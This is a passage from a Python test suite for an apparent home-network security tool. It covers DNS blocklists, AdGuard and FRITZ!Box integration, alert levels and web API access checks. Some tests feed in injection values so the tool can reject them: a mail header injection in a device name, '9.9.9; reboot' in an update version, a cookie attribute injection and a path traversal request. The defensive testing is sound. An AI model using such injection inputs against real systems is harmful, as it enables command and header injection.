        self.assertIs(p.blocker("x.de"), self.ff)
        p.set_mode("action", UI_WHO)
        p.block(devs["Samsung-TV"], "c2.demo-botnet.example", 60, UI_WHO)
        with self.assertRaises(PolicyError):  # blocked for everybody already
            p.block(devs["ESP-Sensor"], "c2.demo-botnet.example", 60, UI_WHO)
        p.block(devs["ESP-Sensor"], "log.unknown-service.cn", 60, UI_WHO)
        token = self.app.store.get("fritzfilter_token")
        self.assertEqual(self.get(f"/blocklist/{token}.txt"),
                         (200, "blocked.cyberhomeguard.invalid\nc2.demo-botnet.example\nlog.unknown-service.cn\n"))
        self.assertEqual(self.app.store.get("fritzfilter_fetched")["ip"], "127.0.0.1")
        self.assertEqual(self.get("/blocklist/falsch-falsch-falsch.txt")[0], 404)
        p.release(next(b["id"] for b in p.active() if b["device_id"] == devs["Samsung-TV"]))
        self.assertEqual(self.ff.domains(), ["log.unknown-service.cn"])
        p.set_mode("monitor", UI_WHO)  # releases everything
        self.assertEqual(self.ff.domains(), [])

    def with_pro(self, *names):
        """HaGeZi Pro as if it had been loaded, with filler so that it passes as a complete list."""
        self.ff.pro = True
        os.makedirs(os.path.dirname(self.ff.pro_path), exist_ok=True)
        with open(self.ff.pro_path, "w") as f:
            f.write("".join(f"{n}\n" for n in (*names, *(f"ad{i}.example" for i in range(1000)))))

    def test_hagezi_pro_with_own_blocks_on_top(self):
        p, tv = self.app.policy, self.app.store.one("SELECT id FROM device WHERE hostname='Samsung-TV'")["id"]
        self.with_pro("tracker.example", "ads.shop.example", "shop.example", "cdn.fine.example", "both.example")
        self.assertEqual(self.ff.text(), "blocked.cyberhomeguard.invalid\n")  # Monitor: no intervention
        p.set_mode("action", UI_WHO)
        p.block(tv, "own.example", 60, UI_WHO)
        p.block(tv, "both.example", 60, UI_WHO)
        # an exception lets through itself, everything below and whatever above would block it as well
        self.app.threats.set_ignore({"ads.shop.example", "fine.example"})
        lines = self.ff.text().split()
        self.assertEqual(lines[1:4], ["both.example", "own.example", "tracker.example"])
        self.assertEqual(lines.count("both.example"), 1)
        self.assertFalse({"ads.shop.example", "shop.example", "cdn.fine.example"} & set(lines))
        self.assertEqual((len(lines), self.ff.state()["total"]), (1004, 1003))
        self.app.threats.set_ignore(set())  # exception withdrawn: back in, not the kept copy
        self.assertIn("ads.shop.example", self.ff.text().split())
        self.ff.pro = False
        self.assertEqual(self.ff.state()["total"], 2)

    def test_detected_threats_go_in_by_themselves(self):
        from cyberhomeguard.threats import parse
        p, now = self.app.policy, time.time()
        devs = {d["hostname"]: d["id"] for d in self.app.store.q("SELECT * FROM device")}
        self.app.threats.replace(parse("t", "Test", "domains", ["evil.example", "bad.example", "worse.example"]))
        p.set_mode("action", UI_WHO)

        def contact(dev, host):
            self.app.rules.threats([(devs[dev], "domain", host, ("Test", host), 443, None, None, "out", {})], now)
            return self.app.store.one("SELECT max(id) id FROM alert")["id"]
        first = contact("Samsung-TV", "c2.evil.example")
        contact("Samsung-TV", "bad.example")
        self.assertEqual(self.ff.own(), [])  # off by default: only proposals
        self.ff.add_detected = True
        self.assertEqual(self.ff.own(), ["bad.example", "evil.example"])  # as listed, with all subdomains
        p.decide(first, False)
        self.assertEqual(self.ff.own(), ["bad.example"])
        self.app.threats.set_ignore({"bad.example"})  # false alarm
        self.assertEqual(self.ff.own(), [])
        self.app.store.x("UPDATE device SET protected=1 WHERE id=?", devs["ESP-Sensor"])
        contact("ESP-Sensor", "worse.example")  # "never block internet" is about the device, not about domains
        self.assertEqual(self.ff.own(), ["worse.example"])
        p.set_mode("monitor", UI_WHO)
        self.assertEqual(self.ff.own(), [])

    def test_loading_hagezi_pro(self):
        from cyberhomeguard.module import fritzfilter
        good = "# comment\n" + "".join(f"ad{i}.example\n" for i in range(6000)) + "<html>\nno domain here\n"
        answers = [good, OSError("offline"), "<html>login</html>", "".join(f"x{i}.example\n" for i in range(1100))]
        real, asked = fritzfilter.urllib.request.urlopen, []

        def urlopen(req, timeout):
            asked.append(req.full_url)
            a = answers.pop(0)
            if isinstance(a, Exception):
                raise a
            return io.BytesIO(a.encode())
        fritzfilter.urllib.request.urlopen = urlopen
        try:
            self.ff.load_pro()
            self.ff.load_pro()  # still fresh: not fetched again
            self.assertEqual((len(asked), self.ff.pro_error), (1, ""))
            for _ in range(3):  # unreachable, no list, far too short: the good list stays
                os.utime(self.ff.pro_path, (1, time.time() - 90000))
                self.ff.load_pro()
                self.assertTrue(self.ff.pro_error)
                with open(self.ff.pro_path) as f:
                    self.assertEqual(f.read().split(), [f"ad{i}.example" for i in range(6000)])
        finally:
            fritzfilter.urllib.request.urlopen = real

    def test_guide_in_the_interface(self):
        self.assertEqual(self.req("/api/fritzfilter")[0], 401)
        self.req("/api/login", {"password": "richtig-lang"})
        self.ff.box = {"model": "FRITZ!Box 7530", "version": "164.08.26", "support": "no"}
        d = self.req("/api/fritzfilter")[1]
        self.assertTrue(d["url"].endswith(f"/blocklist/{self.app.store.get('fritzfilter_token')}.txt"))
        self.assertEqual((d["box"]["support"], d["box"]["fritzos"], d["fetched"]), ("no", "8.26", None))
        self.get(f"/blocklist/{self.app.store.get('fritzfilter_token')}.txt")
        self.assertEqual(self.req("/api/fritzfilter")[1]["box"]["support"], "yes")  # it fetches the list: it has it
        for k in ("yes", "maybe", "no"):
            self.assertIn(f"ff.support_{k}", i18n.catalog("pl"))
        titles = {m["name"]: m["title"] for m in self.req("/api/status")[1]["modules"]}
        self.assertEqual(titles, {"fritzfilter": "FRITZ!Box-DNS-Filter"})
        titles = {m["name"]: m["title"] for m in self.req("/api/status", lang="pl")[1]["modules"]}
        self.assertEqual(titles, {"fritzfilter": "Filtr DNS FRITZ!Box"})
        self.assertEqual(i18n.catalog("de")["module.threats"], "Bedrohungslisten")


class Others(unittest.TestCase):
    def test_adguard(self):
        srv = mocks.serve(mocks.AdGuard, rules=["||meins.de^"], log=[
            {"time": "2026-12-17T10:00:00.123456789+01:00", "client": "192.168.178.60", "reason": "FilteredBlackList",
             "question": {"name": "ads.example.com", "type": "A"}, "answer": []}])
        app = make({"adguard": {"url": f"http://127.0.0.1:{srv.server_address[1]}"}})
        m = app.modules[0]
        m.start()
        wait(lambda: app.engine.stats["dns"] == 1)
        time.sleep(.1)
        app.registry.saw_mac("192.168.178.60", "02:00:00:00:01:3c")
        app.engine.flush(time.time())
        self.assertEqual(app.store.one("SELECT blocked FROM target")["blocked"], 1)
        app.policy.set_mode("action")
        bid = app.policy.block(1, "ads.example.com", None, "ui")
        self.assertEqual(srv.rules[-1], "||ads.example.com^")
        app.policy.release(bid)
        self.assertEqual(srv.rules, ["||meins.de^"])
        m.stop()

    def test_router_of_any_home_network(self):
        # Not every home uses 192.168.178.x: the suggestion is the gateway, names are resolved, host:port is understood.
        from cyberhomeguard import net
        route = ("Iface\tDestination\tGateway \tFlags\tRefCnt\tUse\tMetric\tMask\n"
                 "eth0\t00000000\t0102A8C0\t0003\t0\t0\t100\t00000000\n"
                 "eth0\t0002A8C0\t00000000\t0001\t0\t0\t100\t00FFFFFF\n")
        with mock.patch("builtins.open", mock.mock_open(read_data=route)):
            self.assertEqual(net.gateways(), ["192.168.2.1"])
            self.assertEqual(net.default_router(), "192.168.2.1")
        with mock.patch("builtins.open", side_effect=OSError):
            self.assertEqual(net.default_router(), "fritz.box")
            self.assertEqual(net.router_ips({"module": {"fritzbox": {"host": "localhost:49000"}}}), {"127.0.0.1"} |
                             net.addresses("localhost"))
            self.assertEqual(net.router_ips({"module": {"fritzbox": {"host": "[fd00::1]"}}}), {"fd00::1"})
            self.assertEqual(net.addresses("does-not-exist.invalid"), set())

    def test_adguard_behind_the_fritzbox(self):
        # Reported: AdGuard is the upstream of the FRITZ!Box, devices ask the box. AdGuard's log only shows the box
        # (192.168.178.1), so rules per device ($client) would never apply.
        log = [{"time": f"2026-12-24T07:29:{i:02d}.086+01:00", "client": "192.168.178.1", "reason": "FilteredBlackList",
                "question": {"name": "rtb-config.samsungads.com", "type": "AAAA"}, "answer": []} for i in range(55)]
        srv = mocks.serve(mocks.AdGuard, rules=["||meins.de^"], log=[])
        app = make({"adguard": {"url": f"http://127.0.0.1:{srv.server_address[1]}", "interval_s": 0.05}})
        app.registry.update_hosts([{"ip": "192.168.178.60", "mac": "02:00:00:00:01:3c", "name": "Samsung-TV"},
                                   {"ip": "192.168.178.71", "mac": "02:00:00:00:01:47", "name": "ESP-Sensor"}])
        sim.World(app.engine).talk(T0, 60, "netflix.com", 0, 0)
        sim.World(app.engine).talk(T0, 71, "tuya.com", 0, 0)
        app.engine.flush(T0 + 10)
        devs = {d["hostname"]: d["id"] for d in app.store.q("SELECT * FROM device")}
        m = app.modules[0]
        m.routers = lambda: {"192.168.178.1"}
        m.start()
        wait(lambda: m.ready)
        app.policy.set_mode("action")
        bid = app.policy.block(devs["Samsung-TV"], "rtb-config.samsungads.com", None, "ui")
        self.assertEqual(srv.rules, ["||meins.de^", MARK, "||rtb-config.samsungads.com^"])
        srv.log = log  # now the log shows: everything comes from the box
        wait(lambda: m.forwarded)
        self.assertIn("rtb-config.samsungads.com", app.engine.filtered)  # who asked is unknown, but it was blocked
        self.assertIn("leitet DNS weiter", de_ref(m.status))
        n = app.engine.stats["dns"]
        srv.log = [dict(r, time=r["time"].replace("07:29", "07:31")) for r in log] + log
        time.sleep(.3)
        self.assertEqual(app.engine.stats["dns"], n)  # the box asks for the house: the capture sees who asked the box
        app.policy.release(bid)
        self.assertEqual(srv.rules, ["||meins.de^"])
        m.stop()

    def test_adguard_forwarding_does_not_flap(self):
        app = make({"adguard": {"url": "http://127.0.0.1:1"}})
        m, seen = app.modules[0], []
        for share in (75, 85, 75, 85, 55, 45, 75, 85):  # some devices ask AdGuard directly, the others the box
            m.recent.clear()
            m.recent.extend(["192.168.178.1"] * share + ["192.168.178.60"] * (100 - share))
            m._forwarding({"192.168.178.1"})
            seen.append(m.forwarded)
        self.assertEqual(seen, [False, True, True, True, True, False, False, True])

    def test_adguard_takes_over_the_blocks_from_the_database(self):
        old = "||a.example^$client='192.168.178.60'"
        srv = mocks.serve(mocks.AdGuard, rules=["||meins.de^", MARK, old], log=[],
                          dns={"blocking_mode": "custom_ip", "blocking_ipv4": "93.0.0.9", "blocking_ipv6": "2003::9"})
        app = make({"adguard": {"url": f"http://127.0.0.1:{srv.server_address[1]}", "interval_s": 0.05}})
        app.store.set("adguard_rules", {"1|a.example": old})
        app.store.set("mode", "action")
        for dom in ("a.example", "b.example"):  # b: blocked elsewhere before AdGuard was added
            app.store.x("INSERT INTO block(created,device_id,domain,module,ip,origin,reason,state) "
                        "VALUES(0,1,?,'adguard','','ui','','active')", dom)
        m = app.modules[0]
        m.start()
        want = ["||meins.de^", MARK, "||a.example^", MARK, "||b.example^"]
        wait(lambda: srv.rules == want)
        self.assertLess({"93.0.0.9", "2003::9", "0.0.0.0"}, app.engine.sinkholes)
        app.policy.leaving("adguard")  # switched off in the settings
        time.sleep(.2)
        self.assertEqual(srv.rules, ["||meins.de^"])
        m.stop()

    def test_every_blocking_mode_counts_as_blocked(self):
        app, dev = make(), "192.168.178.60"
        sim.World(app.engine).talk(T0, 60, "netflix.com", 0, 0)
        app.engine.sinkholes = app.engine.sinkholes | {"93.0.0.9"}
        app.threats.replace(parse("t", "T", "domains", [f"evil{i}.example" for i in range(5)]))
        for i, (ips, rcode) in enumerate(((["0.0.0.0"], 0), ([], 3), ([], 5), (["93.0.0.9"], 0), (["192.168.178.2"], 0))):
            app.engine.on_dns(T0 + 1, dev, f"evil{i}.example", ips, rcode=rcode)
        app.engine.flush(T0 + 100)
        self.assertIsNone(app.store.one("SELECT * FROM alert WHERE rule='threat'"))

    def test_nxdomain_from_a_filter_is_no_malware(self):
        import random
        rnd = random.Random(3)
        names = ["".join(rnd.choice("abcdefghijklmnopqrstuvwxyz0123456789") for _ in range(14)) + ".example" for _ in range(80)]
        for said in (True, False):
            app = make()
            sim.World(app.engine).talk(T0, 60, "netflix.com", 0, 0)
            app.engine.flush(T0 + 10)
            app.engine.filter_said(T0, "other.example")
            for n in names:
                app.engine.on_dns(T0 + 20, "192.168.178.60", n, [], rcode=3)
            app.engine.flush(T0 + 30)  # the log of the filter is not there yet: nothing is decided
            self.assertIsNone(app.store.one("SELECT * FROM alert WHERE rule='random_names'"))
            if said:
                for n in names:
                    app.engine.filter_said(T0 + 20, n.upper())
            app.engine.flush(T0 + 100)
            self.assertEqual(bool(app.store.one("SELECT * FROM alert WHERE rule='random_names'")), not said)

    def test_away_device_does_not_keep_its_address(self):
        app = make()
        old = {"ip": "192.168.178.60", "mac": "02:00:00:00:09:09", "name": "Alt", "active": False}
        new = {"ip": "192.168.178.60", "mac": "02:00:00:00:01:3c", "name": "Neu", "active": True}
        for hosts in ([old, new], [new, old]):
            app.registry.update_hosts(hosts)
            self.assertEqual(app.registry.arp["192.168.178.60"], "02:00:00:00:01:3c")

    def test_accepted_contact_beats_later_unanswered_one(self):
        e = make().engine
        e._hit("192.168.178.60", "ip", "45.1.1.1", ("L", "x"), 22, None, way="in", ev={"time": 1})
        e._hit("192.168.178.60", "ip", "45.1.1.1", ("L", "x"), 22, None, way="in-unanswered", ev={"time": 2})
        self.assertEqual([h[4] for h in e.hits.values()], ["in"])

    def test_waiting_alerts_survive_a_restart(self):
        srv = mocks.Smtp()
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        mail = {"mail": {"server": "127.0.0.1", "port": srv.server_address[1], "encryption": "none", "batch_s": 0,
                         "from": "a@example.org", "to": ["b@example.org"]}}
        app = make(mail)
        alert = {"level": "critical", "title": "T", "device": "TV", "text": "x", "time": "", "note": ""}
        app.modules[0].alert(alert)  # and now the settings are saved
        again = make()
        again.store.set("mail_queue", app.store.get("mail_queue"))
        from cyberhomeguard.module import load
        m = load("mail", mail["mail"], again)
        m.start()
        wait(lambda: srv.mails)
        wait(lambda: not again.store.get("mail_queue"))
        m.stop()
        srv.shutdown()

    def test_webhook_tries_again(self):
        from cyberhomeguard.module import webhook
        app, fail, got = make({"webhook": {"url": "http://127.0.0.1:9"}}), [1], []

        def post(self, job):
            if fail:
                raise OSError("weg")
            got.append(job["title"])
        with mock.patch.object(webhook.Webhook, "_post", post):
            m = app.modules[0]
            m.alert({"title": "T"})
            t = threading.Thread(target=lambda: self.assertRaises(OSError, m.run))
            t.start()
            t.join(5)
            self.assertEqual(len(app.store.get("webhook_queue")), 1)
            fail.clear()
            threading.Thread(target=m.run, daemon=True).start()
            wait(lambda: got == ["T"])
            m.stop()

    def test_next_critical_alert_is_mailed_again(self):
        app = make()
        f = with_fake(app)
        sent = f.sent = []
        f.alert = lambda a: sent.append(a["id"])
        sim.World(app.engine).talk(T0, 60, "netflix.com", 0, 0)
        app.engine.flush(T0 + 10)
        dev = app.store.one("SELECT * FROM device")
        for host, ts in (("a.example", T0), ("b.example", T0 + 60), ("c.example", T0 + 5 * 86400)):
            app.rules._alert("threat", dev, host, "x", ts)
        self.assertEqual(sent, [1, 3])  # the second belongs to the first, days later it is news

    def test_incomplete_module_does_not_stop_the_service(self):
        cfg = make().file_cfg
        cfg["module"] = {"mail": {}, "adguard": {"url": "http://[abc"}, "webhook": {}}
        with self.assertRaises((ValueError, KeyError)):
            App(copy.deepcopy(cfg), ":memory:")
        app = App(copy.deepcopy(cfg), ":memory:", tolerant=True)
        for m in app.modules:
            m.start()
        self.assertEqual({m.name for m in app.modules if not m.ready}, {"mail", "adguard", "webhook"})
        self.assertIn("server", de_ref(app.modules[0].status))

    def test_dns_server(self):
        up = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        up.bind(("127.0.0.1", 0))

        def upstream():
            while True:
                q, a = up.recvfrom(4096)
                up.sendto(sim.dns_reply(P.parse_dns(q)["name"], ["93.1.2.3"], int.from_bytes(q[:2], "big")), a)
        threading.Thread(target=upstream, daemon=True).start()
        app = make({"dns": {"listen": ["127.0.0.1"], "port": 0, "upstream": [f"127.0.0.1#{up.getsockname()[1]}"]}})
        m = app.modules[0]
        m.start()
        wait(lambda: m.ready)
        m.lists = {"werbung.example"}

        def ask(name):
            with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
                s.settimeout(3)
                s.sendto(sim.dns_query(name, 99), m.servers[0].server_address)
                return P.parse_dns(s.recv(4096))
        self.assertEqual(ask("ok.example")["ips"], [b"\x5d\x01\x02\x03"])
        self.assertEqual(ask("x.werbung.example")["rcode"], 0)  # monitor never blocks
        app.policy.set_mode("action")
        r = ask("x.werbung.example")
        self.assertEqual((r["rcode"], r["id"], r["ips"]), (3, 99, []))
        self.assertEqual(ask("ok.example")["rcode"], 0)
        self.assertIsNone(m.answer(sim.dns_query("a.de"), "8.8.8.8"))
        m.stop()

    def test_lists(self):
        got = dnsmod.load_list(["# x", "0.0.0.0 a.example # y", "b.example", "||c.example^", "@@||d.example^", "||e.example^$third-party"])
        self.assertEqual(got, {"a.example", "b.example", "c.example"})

    def test_mail(self):
        srv = mocks.Smtp()
        app = make({"mail": {"server": "127.0.0.1", "port": srv.server_address[1], "encryption": "none",
                             "from": "hw@example.org", "to": "ich@example.org", "batch_s": 0}}, learn_days=1)
        app.store.set("installed", T0 - 10 * 86400)
        app.store.set("values", {"notify_from": "info"})  # new devices are information
        app.modules[0].start()
        app.registry.update_hosts([{"ip": "192.168.178.60", "mac": "02:00:00:00:01:3c", "name": "TV\r\nBcc: boese@example.org"}])
        sim.World(app.engine).talk(T0, 60, "netflix.com", 1, 1)
        app.engine.flush(T0 + 10)
        wait(lambda: srv.mails)
        m = email.message_from_bytes(srv.mails[0], policy=email.policy.default)
        self.assertIn("Info: Neues Gerät", m["Subject"])
        self.assertIn("Kein Grund zur Sorge", m.get_content())
        self.assertIsNone(m["Bcc"])
        self.assertIn("192.168.178.60", m.get_content())
        self.assertEqual(app.report(7)[0], "Wochenbericht")


class Levels(unittest.TestCase):
    """Three levels, and one setting from which level on the user hears about it."""
    def setUp(self):
        self.app = make(learn_days=1)
        self.sent = []
        self.app.notify = lambda aid: self.sent.append(self.app.store.one("SELECT rule, level FROM alert WHERE id=?", aid))
        self.app.policy.notify = self.app.notify
        self.app.store.set("installed", T0 - 10 * 86400)
        from cyberhomeguard.web import Api
        self.api = Api(self.app)

    def alerts(self):
        self.app.registry.update_hosts([{"ip": "192.168.178.60", "mac": "02:00:00:00:01:3c", "name": "TV"}])
        sim.World(self.app.engine).talk(T0, 60, "netflix.com", 1, 1)  # new device: info
        self.app.engine.flush(T0 + 10)
        self.app.threats.replace(parse("d", "Test", "domains", ["c2.demo-botnet.example"]))
        sim.World(self.app.engine).talk(T0 + 20, 60, "c2.demo-botnet.example", 0, 0)  # threat: critical
        self.app.engine.flush(T0 + 80)

    def two_devices(self):
        self.app.registry.update_hosts([{"ip": "192.168.178.60", "mac": "02:00:00:00:01:3c", "name": "Samsung"},
                                        {"ip": "192.168.178.61", "mac": "02:00:00:00:01:3d", "name": "iPhone"}])
        w = sim.World(self.app.engine)
        w.talk(T0, 60, "netflix.com", 0, 0)
        w.talk(T0, 61, "apple.com", 0, 0)
        self.app.engine.flush(T0 + 10)
        return {d["hostname"]: d for d in self.app.store.q("SELECT * FROM device")}

    def test_turn_alerts_off_and_on(self):
        from cyberhomeguard.i18n import msg
        from cyberhomeguard.web import ApiError
        devs, now, st = self.two_devices(), time.time(), self.app.store
        tv, phone = devs["Samsung"], devs["iPhone"]
        st.x("DELETE FROM alert")
        raised = lambda rule, d, n: self.app.rules._alert(rule, d, f"{n}.example", msg("alert.new_target", target="x"), now)
        states = lambda: [(a["device_id"], a["rule"], a["state"]) for a in st.q("SELECT * FROM alert ORDER BY id")]
        raised("new_target", tv, 1)
        raised("new_target", phone, 1)
        raised("tracker", phone, 1)
        st.x("UPDATE alert SET state='open' WHERE rule='tracker'")
        card = next(v for v in self.api.get_alerts({"filter": "all"})["incidents"] if v["device_id"] == phone["id"]
                    or len(v["devices"]) > 1)
        self.assertIn("new_target", [r["id"] for r in card["rules"]])
        self.api.post_mute({"rule": "new_target", "devices": [phone["id"]], "on": True})
        raised("new_target", phone, 2)
        raised("new_target", tv, 2)
        self.assertEqual(states(), [(tv["id"], "new_target", "new"), (phone["id"], "new_target", "done"),
                                    (phone["id"], "tracker", "open"), (tv["id"], "new_target", "new")])
        self.assertEqual([(m["rule"], m["device"]) for m in self.api.get_settings({})["muted"]], [("new_target", "iPhone")])
        self.api.post_mute({"rule": "new_target", "devices": [phone["id"]], "on": False})
        raised("new_target", phone, 3)
        self.assertEqual(len(states()), 5)
        self.api.post_mute({"rule": "tracker", "on": True})  # everywhere; the open proposal is answered too
        raised("tracker", tv, 4)
        self.assertEqual([s for s in states() if s[1] == "tracker"], [(phone["id"], "tracker", "done")])
        self.assertFalse(self.api.get_settings({})["rules"]["tracker"]["enabled"])
        for bad in ({"rule": "x", "on": True}, {"rule": "tracker", "devices": [999], "on": True}):
            self.assertRaises(ApiError, self.api.post_mute, bad)
        self.api.post_mute({"rule": "scan", "devices": [phone["id"]], "on": True})
        st.merge_device(phone["id"], tv["id"])
        self.assertEqual(st.q("SELECT * FROM mute"), [{"device_id": tv["id"], "rule": "scan"}])

    def test_same_finding_on_several_devices_is_one_card(self):
        # Reported: "DNS-Umgehung" for Samsung and for the iPhone, both dns.google, as two cards
        from cyberhomeguard.i18n import msg
        devs, now = self.two_devices(), time.time()
        for name in ("Samsung", "iPhone"):
            self.app.rules._alert("dns_bypass", devs[name], "dns.google", msg("alert.dns_bypass_plain", host="dns.google"),
                                  now)
            self.app.rules._alert("threat", devs[name], "c2.demo-botnet.example", msg("alert.threat", host="x"),
                                  now + 3 * 3600)  # later: an incident of its own
        cards = self.api.get_alerts({"filter": "all"})["incidents"]
        bypass = [v for v in cards if v["rule"] == "dns_bypass"]
        self.assertEqual(len(bypass), 1)
        self.assertEqual(sorted(d["name"] for d in bypass[0]["devices"]), ["Samsung", "iPhone"])
        self.assertEqual(len(bypass[0]["ids"]), 2)  # each device keeps its own incident
        self.assertEqual(len([v for v in cards if v["rule"] == "threat"]), 2)  # critical: each device on its own
        for vid in bypass[0]["ids"]:
            self.api.post_incident({"id": vid, "action": "seen"})
        self.assertFalse([v for v in self.api.get_alerts({})["incidents"] if v["rule"] == "dns_bypass"])

    def test_new_version_is_reported_once(self):
        from cyberhomeguard import __version__, updates
        page = {"v": __version__}

        class H(mocks.Quiet):
            def do_GET(self):
                self.out(json.dumps({"tag_name": "v" + page["v"]}))
        srv = mocks.serve(H)
        sent = []
        self.app.message = lambda s, t: sent.append((de_ref(s), de_ref(t)))
        u = self.app.updates
        u.url = f"http://127.0.0.1:{srv.server_address[1]}/releases/latest"
        self.assertIsNone(u.check())  # switched off
        self.app.cfg["general"]["update_check"] = True
        self.assertEqual((u.check(), u.available(), sent), (__version__, None, []))  # up to date
        page["v"] = "9.9.9"
        u.check()
        u.check()
        self.assertEqual(u.available(), "9.9.9")
        self.assertEqual(self.api.get_status({})["update"], "9.9.9")
        self.assertEqual([x for x, _ in sent], ["CyberHomeGuard 9.9.9 ist da"])  # once per version
        self.assertIn("git checkout -q v9.9.9 && sudo ./install.sh", sent[0][1])
        self.assertIn("v9.9.9", self.api.get_status({})["update_command"])
        page["v"] = "9.9.9; reboot"
        self.assertIsNone(u.check())  # nothing foreign gets into the command
        with mock.patch.dict(os.environ, CYBERHOMEGUARD_ADDON="1"):  # Home Assistant takes care of it
            self.assertIsNone(u.available())
            general = self.api.get_config({})["sections"][0]["fields"]
            self.assertNotIn("general.update_check", [f["path"] for f in general])
        self.assertEqual(updates.number("0.9.10") > updates.number("0.9.9"), True)  # not compared as text
        self.app.cfg["general"]["update_check"] = False
        self.assertIsNone(u.available())

    def test_three_levels(self):
        from cyberhomeguard.rules import LEVELS, RULES
        self.assertEqual(LEVELS, ("critical", "warning", "info"))
        self.assertEqual({r["level"] for r in RULES.values()}, set(LEVELS))
        self.assertEqual((RULES["threat"]["level"], RULES["scan"]["level"], RULES["tracker"]["level"]),
                         ("critical", "warning", "info"))
        for lvl in LEVELS:
            for lang in ("en", "de", "pl"):
                self.assertIn(f"level.{lvl}.meaning", i18n.catalog(lang))

    def test_from_warning_on_by_default(self):
        self.alerts()
        self.assertEqual([r["rule"] for r in self.sent], ["threat"])  # no mail about the new device
        self.assertEqual(self.api.get_status({})["new"], 1)
        listed = self.api.get_alerts({})
        self.assertEqual(([v["rule"] for v in listed["incidents"]], listed["below"]), (["threat"], 1))
        self.assertEqual(len(self.api.get_alerts({"filter": "all"})["incidents"]), 2)

    def test_everything_from_info_on(self):
        self.api.post_settings({"values": {"notify_from": "info"}})
        self.alerts()
        self.assertEqual(sorted(r["rule"] for r in self.sent), ["new_device", "threat"])
        self.assertEqual((self.api.get_status({})["new"], self.api.get_alerts({})["below"]), (2, 0))

    def test_only_critical(self):
        self.api.post_settings({"values": {"notify_from": "critical"}})
        self.alerts()
        self.assertEqual([r["rule"] for r in self.sent], ["threat"])
        with self.assertRaises(Exception):
            self.api.post_settings({"values": {"notify_from": "laut"}})

    def test_old_notices_become_info(self):
        self.app.store.x("INSERT INTO alert(ts, last_ts, device_id, rule, level, text, state) "
                         "VALUES(1, 1, 1, 'beacon', 'notice', '', 'new')")
        self.app.store.db.execute("UPDATE alert SET level='info' WHERE level='notice'")  # what Store() does on start
        self.assertIn("UPDATE alert SET level='info' WHERE level='notice'", open(__import__("cyberhomeguard.store").store.__file__).read())
        self.assertEqual(self.app.store.one("SELECT level FROM alert WHERE rule='beacon'")["level"], "info")


class Web(unittest.TestCase):
    def setUp(self):
        from cyberhomeguard.web import Server, hash_password
        self.app = make()
        with_fake(self.app)
        self.app.store.set("password", hash_password("richtig-lang"))
        sim.World(self.app.engine).talk(time.time(), 60, "netflix.com", 1, 1)
        self.app.engine.flush(time.time() + 10)
        self.srv = Server(self.app)
        threading.Thread(target=self.srv.serve_forever, daemon=True).start()
        self.op = urllib.request.build_opener(urllib.request.ProxyHandler({}), urllib.request.HTTPCookieProcessor())

    def tearDown(self):
        self.srv.shutdown()
        self.srv.server_close()

    def req(self, path, body=None, head=True, lang=None):
        h = {"X-CyberHomeGuard": "1"} if head else {}
        if lang:
            h["X-Lang"] = lang
        r = urllib.request.Request(f"http://127.0.0.1:{self.srv.server_address[1]}{path}",
                                   json.dumps(body).encode() if body is not None else None, h)
        try:
            with self.op.open(r) as f:
                return f.status, json.loads(f.read())
        except urllib.error.HTTPError as e:
            return e.code, json.loads(e.read())

    def test_languages(self):
        self.assertEqual(self.req("/api/login", {"password": "richtig-lang"}, lang="pl")[0], 200)
        self.assertEqual(self.req("/api/login", {"password": "x"}, lang="pl")[1]["error"], "Hasło jest nieprawidłowe.")
        with self.op.open(f"http://127.0.0.1:{self.srv.server_address[1]}/i18n/de.json") as f:
            self.assertEqual(json.loads(f.read())["ui.overview"], "Übersicht")
        for lang, title in (("en", "Known threat"), ("de", "Bekannte Bedrohung"), ("pl", "Znane zagrożenie")):
            rules = self.req("/api/settings", lang=lang)[1]["rules"]
            self.assertEqual(rules["threat"]["title"], title)
        self.assertEqual(self.req("/api/device?id=999", lang="de")[1]["error"], "Gerät nicht gefunden.")
        self.assertEqual(self.req("/api/block", {"id": 1}, lang="en")[1]["error"], "Nothing is blocked in monitor mode.")

    def test_inside_home_assistant(self):
        """Shown in a frame under a path of its own; the header counts only in the app, not in other installations."""
        url = f"http://127.0.0.1:{self.srv.server_address[1]}"
        body = json.dumps({"password": "richtig-lang"}).encode()

        def ask(path="/api/hassio_ingress/abc_D-1"):
            r = urllib.request.Request(url + "/api/login", body, {"X-CyberHomeGuard": "1", "X-Ingress-Path": path})
            with urllib.request.build_opener(urllib.request.ProxyHandler({})).open(r) as f:
                return f.headers["Set-Cookie"], f.headers["Content-Security-Policy"]
        cookie, csp = ask()
        self.assertIn("Path=/;", cookie)
        self.assertIn("frame-ancestors 'none'", csp)
        with mock.patch.dict(os.environ, CYBERHOMEGUARD_ADDON="1"):
            cookie, csp = ask()
            self.assertIn("Path=/api/hassio_ingress/abc_D-1/;", cookie)
            self.assertIn("frame-ancestors 'self'", csp)
            self.assertIn("Path=/;", ask("/x; Domain=evil")[0])
        for name in ("index.html", "app.js"):  # absolute addresses would leave the path of Home Assistant
            with open(os.path.join(os.path.dirname(config.__file__), "web", name), encoding="utf-8") as f:
                self.assertNotRegex(f.read(), r"""(?:href=|src=|src: |fetch\()["'`]/""")

    def test_version_is_the_same_everywhere(self):
        from cyberhomeguard import __version__
        root = os.path.dirname(os.path.dirname(config.__file__))
        with open(os.path.join(root, "homeassistant", "cyberhomeguard", "config.yaml"), encoding="utf-8") as f:
            self.assertIn(f'\nversion: "{__version__}"\n', f.read())
        with open(os.path.join(root, "CHANGELOG.md"), encoding="utf-8") as f:
            self.assertIn(f"\n## {__version__}\n", f.read())

    def test_access(self):
        self.assertEqual(self.req("/api/status")[0], 401)
        self.assertEqual(self.req("/api/mode", {"mode": "action"})[0], 401)
        self.assertEqual(self.req("/api/login", {"password": "wrong_protocol"})[0], 403)
        self.assertEqual(self.req("/api/login", {"password": "richtig-lang"})[0], 200)
        for p in ("status", "overview?zeitraum=heute", "overview?zeitraum=30", "devices", "device?id=1&zeitraum=7", "alerts?filter=alle",
                  "blocks", "settings"):
            self.assertEqual(self.req("/api/" + p)[0], 200, p)
        self.assertEqual(self.req("/api/mode", {"mode": "action"}, head=False)[0], 403)  # foreign site
        self.assertEqual(self.req("/../config.py")[0], 404)
        self.assertEqual(self.req("/api/device?id=999")[0], 404)
        self.assertEqual(self.req("/api/device?id=x")[0], 400)
        self.assertEqual(self.req("/api/block", {"id": 1})[0], 409)  # Monitor
        self.assertEqual(self.req("/api/mode", {"mode": "action"})[0], 200)
        self.assertEqual(self.req("/api/block", {"id": 1, "minutes": -5})[0], 400)
